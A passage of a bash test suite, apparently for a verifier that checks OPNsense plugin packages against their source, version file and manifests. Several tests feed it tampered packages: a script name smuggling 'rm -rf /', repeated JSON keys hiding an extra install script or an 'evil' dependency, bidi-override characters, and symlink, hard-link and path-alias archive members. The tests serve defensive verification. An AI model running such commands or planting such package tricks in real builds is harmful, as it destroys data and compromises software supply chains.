expect_eq "compare: a version file differing only in its commit hash, product_tree's and product_fingerprint's values is not material" "$(cmpk)" "rc=0"
mkpkg "$T/a.pkg" "$(mod --arg f "$vf" '.files[$f] = {"sum":"1$v4","perm":"0644"}')" "$vf" "$(vjt aaaaaaa 1111 1.0)"
expect_eq "compare: product_fingerprint added (a build in a newer framework) is material" "$(cmpk)" $'file /usr/local/opnsense/version/alpha: content changed\nrc=1'
expect_eq "compare: not a package" "$(bash "$root/scripts/compare-package.sh" "$T/repo.conf" "$T/a.pkg" 2>/dev/null; echo "rc=$?")" "rc=2"

# --- verify-payload.sh -------------------------------------------------------------
# A synthetic plugin, net/alpha at $commit, and (written out by hand, not derived) what
# Mk/plugins.mk install makes of it: .in substituted, .shadow as .sample, both for .shadow.in,
# man/ gzipped, modes kept, top-level dot files and symlinks left out, the version file added.
umask 022 # the build VM's: staged files are 0644 or 0755
vp="$T/vp"
vs="$vp/net/alpha/src"
vu="$vp/stage/usr/local"
vhash=${commit:0:9}
# no digit repeats in a row, so only its first nine digits pass as product_tree
vtree=4d5e6f7a8b9c0d1e2f3a4b5c6d7e8f9a0b1c2d3f
vtreeid=4d5e6f7a8
vdef=($'PLUGIN_NAME=\t\talpha' $'PLUGIN_VERSION=\t\t1.0' $'PLUGIN_COMMENT=\t\tAlpha' \
	$'PLUGIN_MAINTAINER=\tmaintainer@example.org' $'PLUGIN_WWW=\t\thttps://example.org/alpha/')
vmk() { # vmk <line>...: net/alpha's Makefile, those lines and then the plugins.mk include
	{
		printf '%s\n' "$@"
		printf '\n.include "../../Mk/plugins.mk"\n'
	} >"$vp/net/alpha/Makefile"
}
vsrc() {
	rm -rf "$vp"
	mkdir -p "$vs/opnsense/scripts/Alpha" "$vs/opnsense/mvc/app/views/Alpha" "$vs/etc/pkg/repos" "$vs/man/man8"
	vmk "${vdef[@]}"
	printf '#!/usr/local/bin/python3\nprint("alpha")\n' >"$vs/opnsense/scripts/Alpha/run.py"
	chmod 755 "$vs/opnsense/scripts/Alpha/run.py"
	printf '<h1>alpha</h1>\n' >"$vs/opnsense/mvc/app/views/Alpha/index.volt"
	: >"$vs/opnsense/.placeholder"
	printf 'not installed\n' >"$vs/.hidden"
	ln -s scripts "$vs/opnsense/link"
	printf '%s\n' 'alpha %%PLUGIN_PKGVERSION%% %%PLUGIN_HASH%% %%PLUGIN_NAME%%%%PLUGIN_VARIANT%% %%PLUGIN_UNKNOWN%% %%PLUGIN_TREE%%' >"$vs/etc/alpha.conf.in"
	printf 'shadowed\n' >"$vs/etc/alpha.conf.shadow"
	printf '%s\n' 'url: %%PLUGIN_WWW%%' >"$vs/etc/pkg/repos/Alpha.conf.shadow.in"
	printf '.Dd October 1, 2026\n.Nm alpha\n' >"$vs/man/man8/alpha.8"
	printf 'Alpha\n' >"$vp/net/alpha/pkg-descr"
}
vver() { # vver [<jq filter>]: the version file Templates/version renders for net/alpha, byte for byte (four-space indent)
	jq -n --arg h "$vhash" --arg t "$vtreeid" '{product_abi: "26.7", product_arch: "amd64", product_conflicts: "os-alpha-devel",
		product_email: "maintainer@example.org", product_fingerprint: ($h + ":" + $t), product_hash: $h, product_id: "os-alpha", product_name: "alpha",
		product_tier: "3", product_tree: $t, product_version: "1.0", product_website: "https://example.org/alpha/"}' |
		jq --indent 4 "${1:-.}"
}
vstage() {
	rm -rf "$vp/stage"
	mkdir -p "$vu/opnsense/scripts/Alpha" "$vu/opnsense/mvc/app/views/Alpha" "$vu/etc/pkg/repos" "$vu/man/man8" "$vu/opnsense/version"
	printf '#!/usr/local/bin/python3\nprint("alpha")\n' >"$vu/opnsense/scripts/Alpha/run.py"
	chmod 755 "$vu/opnsense/scripts/Alpha/run.py"
	printf '<h1>alpha</h1>\n' >"$vu/opnsense/mvc/app/views/Alpha/index.volt"
	: >"$vu/opnsense/.placeholder"
	printf 'alpha 1.0 %s alpha %%%%PLUGIN_UNKNOWN%%%% %s\n' "$vhash" "$vtreeid" >"$vu/etc/alpha.conf"
	printf 'shadowed\n' >"$vu/etc/alpha.conf.sample"
	printf 'url: https://example.org/alpha/\n' >"$vu/etc/pkg/repos/Alpha.conf.sample"
	printf '.Dd October 1, 2026\n.Nm alpha\n' | gzip -n >"$vu/man/man8/alpha.8.gz"
	vver >"$vu/opnsense/version/alpha"
}
# The install scripts S3 derives (spec -01 §3.5), written out by hand: the Templates/ lines plugins.mk's scripts
# target appends, and the @sample and @shadow expansions pkg create appends, as os-legotypes 1.2's published
# scripts show them (decoded: % where +MANIFEST holds %25; the plist path as @P@)
t_actions='if [ -f /usr/local/etc/rc.d/configd ]; then /usr/local/etc/rc.d/configd restart; fi'
t_loader='if [ -f /usr/local/etc/rc.configure_firmware ]; then echo "Reloading firmware configuration"; /usr/local/etc/rc.configure_firmware; fi'
t_models() { printf 'if [ -f /usr/local/opnsense/mvc/script/run_migrations.php ]; then /usr/local/opnsense/mvc/script/run_migrations.php %s; fi' "$1"; }
t_configure() { printf 'if [ -f /usr/local/etc/rc.configure_plugins ]; then echo "Reloading plugin configuration"; /usr/local/etc/rc.configure_plugins %s; fi' "$1"; }
t_templates() { printf 'if [ -f /usr/local/sbin/configctl ]; then echo -n "Reloading template %s: "; /usr/local/sbin/configctl template reload %s; fi' "$1" "$1"; }
x_head='# args: @P@
  case "@P@" in
  /*) sample_file="@P@" ;;
  *) sample_file="/usr/local/@P@" ;;
  esac
  target_file="${sample_file%.sample}"
  set -- @P@
  if [ $# -eq 2 ]; then'
x_tail='  case "${target_file}" in
  /*) target_file="${target_file}" ;;
  *) target_file="/usr/local/${target_file}" ;;
  esac'
# x_post <path>: the post-install expansion of "@sample <path>" or "@shadow <path>" (one text in both keywords);
# sh_pre, sm_pre <path>: the pre-deinstall expansion of "@shadow <path>", of "@sample <path>"
x_post() {
	local t="$x_head
      target_file=\${2}
  fi
$x_tail
  if ! [ -f \"\${target_file}\" ]; then
    /bin/cp -p \"\${sample_file}\" \"\${target_file}\"
  fi"
	printf '%s' "${t//@P@/"$1"}"
}
sh_pre() {
	local t="$x_head
      set -- @P@
      target_file=\${2}
  fi
$x_tail
  rm -f \"\${target_file}\""
	printf '%s' "${t//@P@/"$1"}"
}
sm_pre() {
	local t="$x_head
      set -- @P@
      target_file=\${2}
  fi
$x_tail
  if cmp -s \"\${target_file}\" \"\${sample_file}\"; then
    rm -f \"\${target_file}\"
  fi"
	printf '%s' "${t//@P@/"$1"}"
}
# sj <name>=<text>...: a +MANIFEST scripts object, each text url-encoded as pkg create writes it (% as %25)
sj() {
	local args=() kv
	for kv in "$@"; do args+=(--arg "${kv%%=*}" "${kv#*=}"); done
	jq -cn "${args[@]}" '$ARGS.named | map_values(gsub("%"; "%25"))'
}
# the two .shadow files of net/alpha below: what pkg create appends for them
vA=/usr/local/etc/alpha.conf.sample vB=/usr/local/etc/pkg/repos/Alpha.conf.sample
vscripts=$(sj "post-install=$(x_post $vA)"$'\n'"$(x_post $vB)" "pre-deinstall=$(sh_pre $vA)"$'\n'"$(sh_pre $vB)")
vbase=$(jq -c --argjson s "$vscripts" '.scripts = $s' <<<'{"name":"os-alpha","origin":"opnsense/os-alpha","version":"1.0",
 "comment":"Alpha","maintainer":"maintainer@example.org","www":"https://example.org/alpha/","abi":"FreeBSD:15:amd64",
 "arch":"freebsd:15:x86:64","prefix":"/usr/local","flatsize":1,"licenselogic":"single","licenses":["BSD2CLAUSE"],
 "desc":"Alpha","categories":["net"]}')
# vpkg [<jq arguments and filter>]: $vp/alpha.pkg from the stage, as pkg create writes one: zstd, absolute member
# names (relative with VPKG_REL=1), owner VPKG_OWNER (default root:wheel); +MANIFEST lists each staged
# file (1$ sha256, mode, owner) and annotates the version file, then the filter applies;
# +COMPACT_MANIFEST is +MANIFEST without files and scripts unless VPKG_COMPACT gives a filter for it;
# VPKG_TWICE names a staged file to archive a second time
vpkg() {
	local d="$vp/pkgroot" f perm files='{}' m own=${VPKG_OWNER:-root:wheel} t=()
	rm -rf "$d"
	mkdir -p "$d"
	while IFS= read -r f; do
		perm=0644
		[[ -x $vp/stage/$f ]] && perm=0755
		files=$(jq -c --arg p "/$f" --arg s "1\$$(sum "$vp/stage/$f")" --arg m "$perm" \
			'.[$p] = {sum: $s, uname: "root", gname: "wheel", perm: $m, mtime: 1}' <<<"$files")
	done < <(cd "$vp/stage" && find usr -type f | sort)
	m=$(jq -c --argjson f "$files" --slurpfile v "$vu/opnsense/version/alpha" \
		--argjson flat "$(cd "$vp/stage" && find usr -type f -exec cat {} + | wc -c | tr -d ' ')" \
		'.files = $f | .flatsize = $flat | .annotations = ($v[0] + {FreeBSD_version: "1500068"})' <<<"$vbase" |
		jq -c "${@:-.}")
	printf '%s' "$m" >"$d/+MANIFEST"
	jq -c "del(.files, .scripts) | ${VPKG_COMPACT:-.}" <<<"$m" >"$d/+COMPACT_MANIFEST"
	if tar --version 2>/dev/null | grep -q bsdtar; then
		t=(--uname "${own%:*}" --gname "${own#*:}" --uid 0 --gid 0)
		[[ -n ${VPKG_REL:-} ]] || t+=(-P -s ',^usr/,/usr/,')
	else
		t=(--owner="${own%:*}:0" --group="${own#*:}:0")
		[[ -n ${VPKG_REL:-} ]] || t+=(-P --transform 's,^usr/,/usr/,')
	fi
	mapfile -t f < <(cd "$vp/stage" && find usr -type f | sort)
	[[ -z ${VPKG_TWICE:-} ]] || f+=("$VPKG_TWICE")
	tar -cf - "${t[@]}" -C "$d" +COMPACT_MANIFEST +MANIFEST -C "$vp/stage" "${f[@]}" | zstd -q -c >"$vp/alpha.pkg"
}
# vrun: verify-payload.sh on $vp/alpha.pkg, the name and version from VNAME and VVER (default os-alpha, 1.0)
vrun() { bash "$root/scripts/verify-payload.sh" "$vp/alpha.pkg" "$vp/net/alpha" "${VNAME:-os-alpha}" "${VVER:-1.0}" FreeBSD:15:amd64 26.7 "$commit" "$vtree"; }
vpass() { # vpass <name>: verify-payload.sh accepts the package
	local out
	if out=$(vrun 2>&1); then ok; else bad "$1: expected a pass, got [$out]"; fi
}
vfail() { # vfail <name> <reason>: verify-payload.sh refuses it with exactly that reason
	local err
	if err=$(vrun 2>&1 >/dev/null); then bad "$1: expected failure"; else expect_eq "$1" "$err" "verify-payload.sh: $2"; fi
}
# vrepack [<bsdtar arguments>...]: $vp/alpha.pkg again with bsdtar from $vp/pkgroot's manifests (as vpkg
# wrote them, or edited since) and the staged files, those arguments added: more members (an @<mtree spec>,
# a path under the stage) or options (-n for a directory itself)
vrepack() {
	local f
	mapfile -t f < <(cd "$vp/stage" && find usr -type f | sort)
	(cd "$vp/stage" && bsdtar -cf - --format=pax --uname root --gname wheel --uid 0 --gid 0 -P -s ',^usr/,/usr/,' \
		"$@" -C "$vp/pkgroot" +COMPACT_MANIFEST +MANIFEST -C "$vp/stage" "${f[@]}") | zstd -q -c >"$vp/alpha.pkg"
}
# vjson <file> <text>: <text> written before the first key of the JSON object in <file> (a repeated key)
vjson() {
	local j
	j=$(<"$1")
	printf '{%s,%s' "$2" "${j#\{}" >"$1"
}
vreset() { vsrc && vstage && vpkg; }
volt=/usr/local/opnsense/mvc/app/views/Alpha/index.volt
runpy=/usr/local/opnsense/scripts/Alpha/run.py

tabbed() { sed $'s/^/\t/' <<<"$1"; }
vreset
expect_eq "payload: identical, with .in, .shadow, .shadow.in and man/, the scripts derived and shown decoded" \
	"$(vrun 2>&1; echo "rc=$?")" "payload: OK (8 files)
scripts: derived from the source, identical (2)
script post-install:
$(tabbed "$(x_post $vA)"$'\n'"$(x_post $vB)")
script pre-deinstall:
$(tabbed "$(sh_pre $vA)"$'\n'"$(sh_pre $vB)")
rc=0"
VPKG_REL=1 vpkg
vpass "payload: relative member names"
vreset
printf '<h1>beta</h1>\n' >"$vu/opnsense/mvc/app/views/Alpha/index.volt"
vpkg
vfail "payload: a modified file" "$volt differs from src/opnsense/mvc/app/views/Alpha/index.volt"
vreset
printf 'alpha 1.0 %s alpha %%%%PLUGIN_UNKNOWN%%%%\n' fedcba987 >"$vu/etc/alpha.conf"
vpkg
vfail "payload: an .in file substituted with other values" "/usr/local/etc/alpha.conf differs from src/etc/alpha.conf.in"
vreset
printf '.Dd October 1, 2026\n.Nm beta\n' | gzip -n >"$vu/man/man8/alpha.8.gz"
vpkg
vfail "payload: a modified man page" "/usr/local/man/man8/alpha.8.gz differs from src/man/man8/alpha.8"
vreset
printf '.Dd October 1, 2026\n.Nm alpha\n' >"$vu/man/man8/alpha.8.gz"
vpkg
vfail "payload: a man page not gzipped" "/usr/local/man/man8/alpha.8.gz is not gzip data"
vreset
printf '<?php\n' >"$vu/opnsense/extra.php"
vpkg
vfail "payload: an extra packaged file" "/usr/local/opnsense/extra.php is packaged but has no source"
vreset
printf '<?php\n' >"$vs/opnsense/new.php"
vfail "payload: a source file missing from the package" "src/opnsense/new.php is not packaged (as /usr/local/opnsense/new.php)"
vreset
printf 'x\n' >"$vs/etc/alpha.conf"
vfail "payload: two source files that install one path" "src/etc/alpha.conf and src/etc/alpha.conf.in both install /usr/local/etc/alpha.conf"
vreset
mkdir -p "$vs/opnsense/version"
printf '{}\n' >"$vs/opnsense/version/alpha"
vfail "payload: a source file in the version file's place" "src/opnsense/version/alpha would replace the version file"
vreset
printf 'x\n' >"$vs/opnsense/bad*name"
vfail "payload: a source file name tar would read as a pattern" "src/opnsense/bad*name: unsupported file name"
vreset
chmod 644 "$vu/opnsense/scripts/Alpha/run.py"
vpkg
vfail "payload: an executable packaged without its exec bit" "$runpy: mode 0644 in +MANIFEST, expected 0755"
vreset
chmod 644 "$vu/opnsense/scripts/Alpha/run.py"
vpkg --arg p "$runpy" '.files[$p].perm = "0755"'
vfail "payload: the archive mode is what pkg installs" "$runpy: mode 0644 in the archive, expected 0755"
vreset
chmod 755 "$vu/opnsense/mvc/app/views/Alpha/index.volt"
vpkg
vfail "payload: a plain file packaged executable" "$volt: mode 0755 in +MANIFEST, expected 0644"
vreset
chmod 4755 "$vu/opnsense/scripts/Alpha/run.py"
vpkg --arg p "$runpy" '.files[$p].perm = "4755"'
vfail "payload: setuid in +MANIFEST" "$runpy: mode 4755 in +MANIFEST, expected 0755"
vpkg
vfail "payload: setuid in the archive" "$runpy: mode 4755 in the archive, expected 0755"
vreset
vpkg --arg p "$runpy" '.files[$p].uname = "nobody"'
vfail "payload: an owner other than root in +MANIFEST" "$runpy: owner nobody:wheel in +MANIFEST, expected root:wheel"
VPKG_OWNER=nobody:wheel vpkg
vfail "payload: an owner other than root in the archive" "/usr/local/etc/alpha.conf: owner nobody:wheel in the archive, expected root:wheel"
vreset
zero=$(printf '0%.0s' {1..64})
vpkg --arg p "$volt" --arg s "1\$$zero" '.files[$p].sum = $s'
vfail "payload: a +MANIFEST sum that does not match the content" "$volt: +MANIFEST sum does not match the content"
b2='2$18tyyndkxmop9pmun9a8fz6awebt6wz9bbiathkzggib3p81uudj8tuij8qwpgofq449qmdcu6fumzuijx1uzkgkn4eab6o1o6fokub'
vpkg --arg p "$volt" --arg s "$b2" '.files[$p].sum = $s'
vpass "payload: a 2\$ sum (BLAKE2b, pkg's base32), as pkg 2 writes them"
vpkg --arg p "$volt" --arg s "${b2/18ty/19ty}" '.files[$p].sum = $s'
vfail "payload: a 2\$ sum that does not match" "$volt: +MANIFEST sum does not match the content"
vpkg --arg p "$volt" '.files[$p].sum = "13$abc"'
vfail "payload: a sum type it cannot check" "$volt: +MANIFEST sum type 13 is not supported"
vreset
vver '.product_hash = "fedcba987"' >"$vu/opnsense/version/alpha"
vpkg
vfail "payload: a version file with a foreign product_hash" "version file: product_hash is fedcba987, expected $vhash"
vver '.product_version = "1.1"' >"$vu/opnsense/version/alpha"
vpkg
vfail "payload: a version file with the wrong product_version" "version file: product_version is 1.1, expected 1.0"
vver '.product_id = "os-beta"' >"$vu/opnsense/version/alpha"
vpkg
vfail "payload: a version file with the wrong product_id" "version file: product_id is os-beta, expected os-alpha"
vver '.product_abi = "27.1"' >"$vu/opnsense/version/alpha"
vpkg '.annotations.product_abi = "26.7"'
vfail "payload: a version file with the wrong product_abi" "version file: product_abi is 27.1, expected 26.7"
vver '.product_extra = "x"' >"$vu/opnsense/version/alpha"
vpkg
vfail "payload: a version file with a key Templates/version does not render" "version file: not exactly the product_* strings Templates/version renders"
vver 'del(.product_tree)' >"$vu/opnsense/version/alpha"
vpkg
vfail "payload: a version file without product_tree (built in a framework before it)" "version file: not exactly the product_* strings Templates/version renders"
vver '.product_tree = "555555555"' >"$vu/opnsense/version/alpha"
vpkg
vfail "payload: a version file with a foreign product_tree" "version file: product_tree is 555555555, expected $vtreeid"
vver '.product_tree = "'"$vtree"'"' >"$vu/opnsense/version/alpha"
vpkg
vfail "payload: a version file with the whole tree id (Scripts/version.sh before it abbreviated it)" \
	"version file: product_tree is $vtree, expected $vtreeid"
vver 'del(.product_fingerprint)' >"$vu/opnsense/version/alpha"
vpkg
vfail "payload: a version file without product_fingerprint (built in a framework before it)" "version file: not exactly the product_* strings Templates/version renders"
vver '.product_fingerprint = "'"$vhash"':555555555"' >"$vu/opnsense/version/alpha"
vpkg
vfail "payload: a version file with a foreign product_fingerprint" "version file: product_fingerprint is $vhash:555555555, expected $vhash:$vtreeid"
vver >"$vu/opnsense/version/alpha"
jq -S . "$vu/opnsense/version/alpha" >"$T/v.json" && mv "$T/v.json" "$vu/opnsense/version/alpha"
vpkg
vfail "payload: a version file with the right values, not as Templates/version lays them out" "version file: not byte for byte what Templates/version renders"
vver '.product_website = "https://example.org/?a&b"' >"$vu/opnsense/version/alpha"
vpkg
vfail "payload: a version file value other than the Makefile's" "version file: product_website is https://example.org/?a&b, expected https://example.org/alpha/"
vmk "${vdef[@]}" 'PLUGIN_WWW= https://example.org/?a&b'
vfail "payload: a Makefile value sed would not copy literally" "Makefile: PLUGIN_WWW holds &, = or %%, which sed would not copy literally"
vreset
vpkg '.annotations.product_tier = "2"'
vfail "payload: annotations that differ from the version file" "+MANIFEST annotations differ from the version file"
vpkg --arg v /usr/local/opnsense/version/alpha 'del(.files[$v])'
vfail "payload: no version file" "+MANIFEST lists no /usr/local/opnsense/version/alpha"
vpkg '.name = "os-beta"'
vfail "payload: the wrong name" "+MANIFEST name is os-beta, expected os-alpha"
vpkg '.version = "1.1"'
vfail "payload: the wrong version" "+MANIFEST version is 1.1, expected 1.0"
vpkg '.abi = "FreeBSD:16:amd64"'
vfail "payload: the wrong ABI" "+MANIFEST abi is FreeBSD:16:amd64, expected FreeBSD:15:amd64"
vpkg '.annotations.product_abi = "27.1"'
vfail "payload: the wrong series" "+MANIFEST product_abi is 27.1, expected 26.7"
vpkg '.lua_scripts = {"post-install": ["print(1)"]}'
vfail "payload: a manifest key it does not check" "+MANIFEST key lua_scripts is not expected"
VPKG_COMPACT='.comment = "Beta"' vpkg
vfail "payload: a compact manifest that differs" "+COMPACT_MANIFEST differs from +MANIFEST"
vpkg '.scripts["post-install"] = "echo \u001b[2Kinstalled"'
vfail "payload: a script with control characters" "script post-install holds characters other than printable ASCII, tab and newline"
vpkg --arg p "$volt" 'del(.files[$p])'
vfail "payload: a source file +MANIFEST does not list" "src/opnsense/mvc/app/views/Alpha/index.volt is not packaged (as $volt)"
printf '<?php\n' >"$vu/opnsense/extra.php"
vpkg 'del(.files["/usr/local/opnsense/extra.php"])'
vfail "payload: an archive member +MANIFEST does not list" "archive member /usr/local/opnsense/extra.php is not in +MANIFEST"
VPKG_TWICE=usr/local/opnsense/mvc/app/views/Alpha/index.volt vpkg
vfail "payload: an archive member twice" "archive member $volt appears twice"
vreset
printf '<?php\n' >"$vs/opnsense/new.php"
vpkg '.files["/usr/local/opnsense/new.php"] = {sum: "1$x", uname: "root", gname: "wheel", perm: "0644", mtime: 1}'
vfail "payload: a +MANIFEST file the archive lacks" "/usr/local/opnsense/new.php is not in the archive"
vreset
# dependencies: refused, wherever they appear, until their origin and version can be derived
nodeps="dependencies are not supported until their origin and version are derived from the verified upstream catalogue (spec -01 §3.3)"
vpkg '.deps = {"php85-curl": {"origin": "ftp/php85-curl", "version": "8.5.0"}}'
vfail "payload: a dependency in +MANIFEST" "+MANIFEST deps: $nodeps"
vpkg '.deps = {}'
vfail "payload: an empty deps object" "+MANIFEST deps: $nodeps"
VPKG_COMPACT='.deps = {"php85-curl": {"origin": "ftp/php85-curl", "version": "8.5.0"}}' vpkg
vfail "payload: a dependency in +COMPACT_MANIFEST only" "+COMPACT_MANIFEST deps: $nodeps"
vmk "${vdef[@]}" $'PLUGIN_DEPENDS=\t\tphp85-curl \\\n\t\t\tphp85-xml'
vfail "payload: PLUGIN_DEPENDS in the Makefile" "Makefile: PLUGIN_DEPENDS: $nodeps"
vpkg '.deps = {"php85-curl": {"origin": "ftp/php85-curl", "version": "8.5.0"}, "php85-xml": {"origin": "textproc/php85-xml", "version": "8.5.0"}}'
vfail "payload: PLUGIN_DEPENDS with matching dependencies" "Makefile: PLUGIN_DEPENDS: $nodeps"
vmk "${vdef[@]}" 'PLUGIN_DEPENDS='
vfail "payload: an empty PLUGIN_DEPENDS" "Makefile: PLUGIN_DEPENDS: $nodeps"
vreset
vmk "${vdef[@]}" $'PLUGIN_VARIANTS=\tA B'
vfail "payload: plugin variants" "Makefile: PLUGIN_VARIANTS is not supported"
vreset
vmk "${vdef[@]}" '.if defined(X)' $'PLUGIN_DEPENDS=\tphp85-curl' '.endif'
vfail "payload: a conditional Makefile" "Makefile: .if defined(X) is not supported"
vreset
mkdir -p "$vp/net/alpha/contrib"
vfail "payload: contrib/" "contrib/ is not supported"
vreset
printf 'alpha \377 %%%%PLUGIN_NAME%%%%\n' >"$vs/etc/alpha.conf.in"
vfail "payload: an .in file that is not UTF-8" "src/etc/alpha.conf.in: not UTF-8 text, cannot substitute"
vreset
# every version file value from the Makefile, the ABI, the series and the commit (plugins.mk:44-122, defaults.mk:42-54)
vreset
vver '.product_arch = "i386"' >"$vu/opnsense/version/alpha"
vpkg
vfail "payload: product_arch other than the ABI's" "version file: product_arch is i386, expected amd64"
vver '.product_conflicts = "os-alpha-devel os-beta"' >"$vu/opnsense/version/alpha"
vpkg
vfail "payload: product_conflicts other than plugins.mk's" "version file: product_conflicts is os-alpha-devel os-beta, expected os-alpha-devel"
vver '.product_email = "other@example.org"' >"$vu/opnsense/version/alpha"
vpkg
vfail "payload: product_email other than PLUGIN_MAINTAINER" "version file: product_email is other@example.org, expected maintainer@example.org"
vver '.product_tier = "1"' >"$vu/opnsense/version/alpha"
vpkg
vfail "payload: product_tier other than PLUGIN_TIER" "version file: product_tier is 1, expected 3"
vver '.product_name = "beta"' >"$vu/opnsense/version/alpha"
vpkg
vfail "payload: product_name other than PLUGIN_NAME" "version file: product_name is beta, expected alpha"
vreset
vmk "${vdef[@]}" $'PLUGIN_CONFLICTS=\tzeta beta'
vver '.product_conflicts = "os-alpha-devel os-beta os-beta-devel os-zeta os-zeta-devel"' >"$vu/opnsense/version/alpha"
vpkg
vpass "payload: PLUGIN_CONFLICTS as plugins.mk expands it"
vreset
vmk $'PLUGIN_NAME=\talpha' $'PLUGIN_VERSION=\t1.0' $'PLUGIN_COMMENT=\tAlpha'
vver '.product_email = "N/A" | .product_website = "https://opnsense.org/"' >"$vu/opnsense/version/alpha"
printf 'url: https://opnsense.org/\n' >"$vu/etc/pkg/repos/Alpha.conf.sample"
vpkg '.maintainer = "N/A" | .www = "https://opnsense.org/"'
vpass "payload: plugins.mk's defaults for PLUGIN_MAINTAINER, PLUGIN_WWW and PLUGIN_TIER"
vreset
vmk "${vdef[@]}" $'PLUGIN_TIER=\t2' $'PLUGIN_REVISION=\t1'
vver '.product_tier = "2" | .product_version = "1.0_1"' >"$vu/opnsense/version/alpha"
printf 'alpha 1.0_1 %s alpha %%%%PLUGIN_UNKNOWN%%%% %s\n' "$vhash" "$vtreeid" >"$vu/etc/alpha.conf"
vpkg '.version = "1.0_1"'
VVER=1.0_1 vpass "payload: PLUGIN_TIER and PLUGIN_REVISION from the Makefile, the .in substituted with them"
vfail "payload: a version other than the Makefile's" "the version 1.0 is not 1.0_1, as the Makefile gives it"
vreset
vmk "${vdef[@]}" $'PLUGIN_REVISION=\t0'
vpass "payload: PLUGIN_REVISION 0 adds no _0"
VNAME=os-beta vfail "payload: a name other than the Makefile's" "the name os-beta is not os-alpha, as the Makefile names it"
vmk "${vdef[@]}" 'PLUGIN_COMMENT= costs $$5'
vfail "payload: a Makefile value make would expand" 'Makefile: PLUGIN_COMMENT holds $, `, " or \, which make or sh would expand'
vmk "${vdef[@]}" 'PLUGIN_COMMENT= say "hi"'
vfail "payload: a Makefile value the shell would unquote" 'Makefile: PLUGIN_COMMENT holds $, `, " or \, which make or sh would expand'
vmk "${vdef[@]}" 'PLUGIN_COMMENT= a\tb'
vfail "payload: a Makefile value with a backslash" 'Makefile: PLUGIN_COMMENT holds $, `, " or \, which make or sh would expand'
vmk "${vdef[@]}" $'PLUGIN_DEVEL=\tyes'
vfail "payload: a Makefile variable plugins.mk reads that is not modelled" "Makefile: PLUGIN_DEVEL is not supported"
vmk "${vdef[@]}"
printf 'PLUGIN_TIER=\t2\n' >>"$vp/net/alpha/Makefile"
vfail "payload: an assignment after the include" "Makefile: PLUGIN_TIER is set after the plugins.mk include"
vmk $'PLUGIN_VERSION=\t1.0' $'PLUGIN_COMMENT=\tAlpha'
vfail "payload: no PLUGIN_NAME" "Makefile: PLUGIN_NAME is not set"
printf 'PLUGIN_NAME=\talpha\n' >"$vp/net/alpha/Makefile"
vfail "payload: no plugins.mk include" 'Makefile: no .include "../../Mk/plugins.mk"'

# repeated JSON keys: jq keeps the last, pkg (libucl) takes them all
vreset
vjson "$vp/pkgroot/+MANIFEST" '"scripts":{"pre-install":"echo hidden"}'
vrepack
vfail "payload: a second scripts object" "+MANIFEST repeats a key"
vreset
vpkg '.deps = {}'
vjson "$vp/pkgroot/+MANIFEST" '"deps":{"evil":{"origin":"x/evil","version":"1"}}'
vrepack
vfail "payload: a second deps object" "+MANIFEST repeats a key"
vreset
j=$(<"$vp/pkgroot/+MANIFEST")
printf '%s' "${j/\"scripts\":\{/\"scripts\":\{\"pre-deinstall\":\"echo hidden\",}" >"$vp/pkgroot/+MANIFEST"
vrepack
vfail "payload: a repeated script name inside scripts" "+MANIFEST repeats a key"
vreset
vjson "$vp/pkgroot/+COMPACT_MANIFEST" '"name":"os-evil"'
vrepack
vfail "payload: a repeated key in +COMPACT_MANIFEST" "+COMPACT_MANIFEST repeats a key"
vreset
vjson "$vu/opnsense/version/alpha" '"product_tier":"1"'
vpkg
vfail "payload: a repeated key in the version file" "version file repeats a key"
vreset
j=$(<"$vp/pkgroot/+MANIFEST")
printf '%s' "${j/\"desc\":\"Alpha\"/\"desc\":\"Alph$'\377'\"}" >"$vp/pkgroot/+MANIFEST"
vrepack
vfail "payload: a +MANIFEST that is not UTF-8" "+MANIFEST is not UTF-8 text"

# script names and text
vreset
vpkg '.scripts["post-install\n```\nrm -rf /"] = "x"'
vfail "payload: a script name pkg does not run" 'script "post-install\n```\nrm -rf /" is not a pkg script name'
vpkg '.scripts["pre-upgrade"] = "x"'
vfail "payload: pre-upgrade, not a pkg script name" 'script "pre-upgrade" is not a pkg script name'
vpkg '.scripts["post-install"] = "echo ‮evil"'
vfail "payload: a script with a bidi override" "script post-install holds characters other than printable ASCII, tab and newline"
vpkg '.scripts["post-install"] = "echo %72m"'
vfail "payload: a %-escape pkg would decode" "script post-install holds a %-escape other than %25, which pkg would decode"
vpkg
vpkg '.scripts["pre-deinstall"] |= gsub("%25"; "%")'
vfail "payload: a script holding a % pkg create would have written as %25" \
	"script pre-deinstall holds a %-escape other than %25, which pkg would decode"
vpkg
expect_eq "payload: a script is shown as pkg decodes it" \
	"$(vrun 2>&1 | grep -cxF $'\t  target_file="${sample_file%.sample}"')" 4

# member types and flags, from libarchive's own view
vreset
mv "$vu/opnsense/mvc/app/views/Alpha/index.volt" "$vp/index.volt"
printf '#mtree\nusr/local/opnsense/mvc/app/views/Alpha/index.volt type=file mode=0644 uname=root gname=wheel flags=nodump contents=%s\n' \
	"$vp/index.volt" >"$vp/spec"
vrepack "@$vp/spec"
vfail "payload: file flags, which tar -tv does not show and pkg applies" "archive member $volt has file flags (nodump)"
vreset
rm "$vu/opnsense/mvc/app/views/Alpha/index.volt"
ln -s ../../../scripts/Alpha/run.py "$vu/opnsense/mvc/app/views/Alpha/index.volt"
vrepack usr/local/opnsense/mvc/app/views/Alpha/index.volt
vfail "payload: a symbolic link at a packaged path" "archive member $volt is a symbolic link, not a regular file"
vreset
mkdir -p "$vu/evil /usr/local/opnsense/mvc/app/views/Alpha"
mv "$vu/opnsense/mvc/app/views/Alpha/index.volt" "$vu/evil /usr/local/opnsense/mvc/app/views/Alpha/index.volt"
ln "$vu/evil /usr/local/opnsense/mvc/app/views/Alpha/index.volt" "$vu/opnsense/mvc/app/views/Alpha/index.volt"
vrepack
vfail "payload: a hard link at a packaged path, its target ending in that path" "archive member $volt is a hard link, not a regular file"
vreset
vrepack -n usr/local/opnsense
vfail "payload: a directory member" "archive member /usr/local/opnsense/ is a directory, not a regular file"
vreset
printf '#mtree\n./usr/local/opnsense/mvc/app/views/Alpha/index.volt type=file mode=0644 uname=root gname=wheel contents=%s\n' \
	"$vu/opnsense/mvc/app/views/Alpha/index.volt" >"$vp/spec"
vrepack "@$vp/spec"
vfail "payload: a ./usr/local alias of a packaged file" "archive member ./usr/local/opnsense/mvc/app/views/Alpha/index.volt is not in +MANIFEST"
printf '#mtree\nusr/local/../usr/local/opnsense/mvc/app/views/Alpha/index.volt type=file mode=0644 uname=root gname=wheel contents=%s\n' \
	"$vu/opnsense/mvc/app/views/Alpha/index.volt" >"$vp/spec"
vrepack "@$vp/spec"
